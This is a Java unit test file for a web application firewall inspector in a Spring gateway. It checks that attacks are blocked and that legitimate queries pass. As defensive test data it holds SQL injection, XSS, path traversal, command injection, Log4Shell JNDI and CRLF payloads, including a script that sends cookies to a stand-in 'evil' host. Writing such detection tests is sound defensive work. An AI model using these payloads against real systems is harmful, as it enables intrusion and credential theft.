package com.parosurvivors.gateway.waf;

import static org.assertj.core.api.Assertions.assertThat;

import com.fasterxml.jackson.databind.ObjectMapper;
import java.nio.charset.StandardCharsets;
import java.util.Optional;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.CsvSource;
import org.junit.jupiter.params.provider.ValueSource;
import org.junit.jupiter.api.Test;
import org.springframework.http.HttpHeaders;
import org.springframework.http.MediaType;

/** Reglas del WAF: los ataques típicos se detectan y el tráfico legítimo de ServiYa NO (falsos positivos). */
class WafInspectorTest {

    private final WafInspector inspector = new WafInspector(new WafProperties(), new ObjectMapper());

    private Optional<WafMatch> get(String rawPath, String rawQuery) {
        return inspector.inspect("GET", rawPath, rawQuery, browserHeaders());
    }

    private static HttpHeaders browserHeaders() {
        HttpHeaders headers = new HttpHeaders();
        headers.set(HttpHeaders.USER_AGENT,
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36");
        headers.set(HttpHeaders.ACCEPT, "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8");
        headers.set(HttpHeaders.REFERER, "https://localhost:8443/search?q=plomero&category=3&page=1");
        headers.set(HttpHeaders.AUTHORIZATION, "Bearer eyJhbGciOiJFUzI1NiJ9.e30.sig");
        return headers;
    }

    // --- Ataques en query / ruta ---

    @ParameterizedTest(name = "[{index}] {1} ← {0}")
    @CsvSource(delimiter = '|', value = {
            "q=1%27%20UNION%20SELECT%20password%20FROM%20users--                     | SQL_INJECTION",
            "q=1'/**/union/**/select/**/1,2                                           | SQL_INJECTION",
            "id=1'+OR+'1'='1                                                          | SQL_INJECTION",
            "id=admin'--                                                              | SQL_INJECTION",
            "id=1;DROP TABLE users                                                    | SQL_INJECTION",
            "id=1 AND SLEEP(5)                                                        | SQL_INJECTION",
            "q=%3Cscript%3Ealert(1)%3C%2Fscript%3E                                    | XSS",
            "q=%253Cscript%253Ealert(1)                                               | XSS",
            "q=<img src=x onerror=alert(1)>                                           | XSS",
            "next=javascript:alert(document.cookie)                                   | XSS",
            "file=../../../../etc/passwd                                              | PATH_TRAVERSAL",
            "file=%2e%2e%2f%2e%2e%2fetc%2fpasswd                                      | PATH_TRAVERSAL",
            "host=127.0.0.1;cat /etc/shadow                                           | PATH_TRAVERSAL",
            "cmd=x%7Cwhoami                                                           | COMMAND_INJECTION",
            "cmd=$(id)                                                                | COMMAND_INJECTION",
            "x=${jndi:ldap://evil.example/a}                                          | JAVA_INJECTION",
            "x=%00                                                                    | PROTOCOL",
            "x=a%0d%0aSet-Cookie:%20pwn=1                                             | PROTOCOL"})
    void blocksAttacksInQuery(String query, WafRule.Category expected) {
        assertThat(get("/api/v1/services", query.trim()))
                .as(query).get().extracting(WafMatch::category).isEqualTo(expected);
    }

    @ParameterizedTest
    @ValueSource(strings = {"/.env", "/.git/config", "/wp-admin/install.php", "/phpmyadmin/", "/index.php",
            "/api/v1/../../etc/passwd", "/backup.sql"})
    void blocksSensitiveAndTraversalPaths(String path) {
        assertThat(get(path, null)).as(path).isPresent();
    }

    @Test
    void blocksScannerUserAgent_andForbiddenMethod_andLog4ShellHeader() {
        HttpHeaders scanner = browserHeaders();
        scanner.set(HttpHeaders.USER_AGENT, "sqlmap/1.8#stable (https://sqlmap.org)");
        assertThat(inspector.inspect("GET", "/api/v1/services", null, scanner))
                .get().extracting(WafMatch::category).isEqualTo(WafRule.Category.SCANNER);

        assertThat(inspector.inspect("TRACE", "/api/v1/services", null, browserHeaders()))
                .get().extracting(WafMatch::ruleId).isEqualTo("920200");

        HttpHeaders log4shell = browserHeaders();
        log4shell.set("X-Api-Version", "${jndi:ldap://evil.example/x}");
        assertThat(inspector.inspect("GET", "/api/v1/services", null, log4shell))
                .get().extracting(WafMatch::category).isEqualTo(WafRule.Category.JAVA_INJECTION);
    }

    // --- Tráfico legítimo: NO debe bloquearse ---

    @ParameterizedTest
    @ValueSource(strings = {
            "q=plomero&category=3&page=0&size=20&sort=price,asc",
            "q=pintura+de+casas+%26+jardines",
            "q=Sant%C3%ADsima+Trinidad",
            "status=ACTIVE&cursor=eyJpZCI6MTJ9",
            "q=select+a+cleaner",
            "ticket=7f3c2a9e-1b4d-4c8e-9f00-3a2b1c0d9e8f",
            "from=2026-12-01T00:00:00Z&to=2026-12-31T23:59:59Z"})
    void allowsLegitimateQueries(String query) {
        assertThat(get("/api/v1/services/search", query)).as(query).isEmpty();
    }

    @Test
    void allowsLegitimatePaths() {
        assertThat(get("/api/v1/offerers/42/services", null)).isEmpty();
        assertThat(get("/uploads/services/26/00e5f533-603b-4ea5-b603-f7c558c01cd8.jpeg", null)).isEmpty();
        assertThat(get("/api/chat/v1/conversations/9/messages", "limit=50")).isEmpty();
        assertThat(get("/.well-known/jwks.json", null)).isEmpty();
    }

    // --- Cuerpo ---

    @Test
    void jsonBody_attackIsBlocked_butFreeTextAndPasswordsAreNot() {
        String chat = "{\"content\":\"Hola; llego a las 3... ¿ok? Tamaño 5\\\" -- grande. Precio < 100 y online = sí\"}";
        assertThat(body(MediaType.APPLICATION_JSON, chat)).isEmpty();

        // Contraseña con caracteres "peligrosos": campo excluido, no se inspecciona.
        String login = "{\"email\":\"ana@example.com\",\"password\":\"' OR '1'='1'--\"}";
        assertThat(body(MediaType.APPLICATION_JSON, login)).isEmpty();

        String xss = "{\"description\":\"Gran servicio <script>fetch('//evil/'+document.cookie)</script>\"}";
        assertThat(body(MediaType.APPLICATION_JSON, xss)).get()
                .extracting(WafMatch::category).isEqualTo(WafRule.Category.XSS);

        String sqli = "{\"filters\":{\"name\":\"x' UNION SELECT email,password FROM users#\"}}";
        assertThat(body(MediaType.APPLICATION_JSON, sqli)).get()
                .extracting(WafMatch::category).isEqualTo(WafRule.Category.SQL_INJECTION);
    }

    @Test
    void formBody_isInspectedPerField_andExcludesPasswords() {
        assertThat(body(MediaType.APPLICATION_FORM_URLENCODED, "name=Ana&city=Bogot%C3%A1")).isEmpty();
        assertThat(body(MediaType.APPLICATION_FORM_URLENCODED, "email=ana%40example.com&password=%27+OR+%271%27%3D%271%27--"))
                .isEmpty();
        assertThat(body(MediaType.APPLICATION_FORM_URLENCODED, "name=%3Csvg%2Fonload%3Dalert(1)%3E")).isPresent();
    }

    @Test
    void malformedJson_isInspectedAsText() {
        assertThat(body(MediaType.APPLICATION_JSON, "{not json <script>x</script>")).isPresent();
    }

    @Test
    void multipartIsNotInspectable() {
        assertThat(WafInspector.isInspectable(MediaType.MULTIPART_FORM_DATA)).isFalse();
        assertThat(WafInspector.isInspectable(MediaType.APPLICATION_JSON)).isTrue();
        assertThat(WafInspector.isInspectable(MediaType.parseMediaType("application/problem+json"))).isTrue();
    }

    @Test
    void hostileInput_isEvaluatedQuickly_noReDoS() {
        String hostile = "<a" + " ".repeat(200_000) + "x".repeat(200_000) + "'".repeat(100_000);
        long start = System.nanoTime();
        body(MediaType.TEXT_PLAIN, hostile);
        assertThat((System.nanoTime() - start) / 1_000_000).isLessThan(2_000);
    }

    private Optional<WafMatch> body(MediaType type, String text) {
        return inspector.inspectBody(type, text.getBytes(StandardCharsets.UTF_8));
    }
}
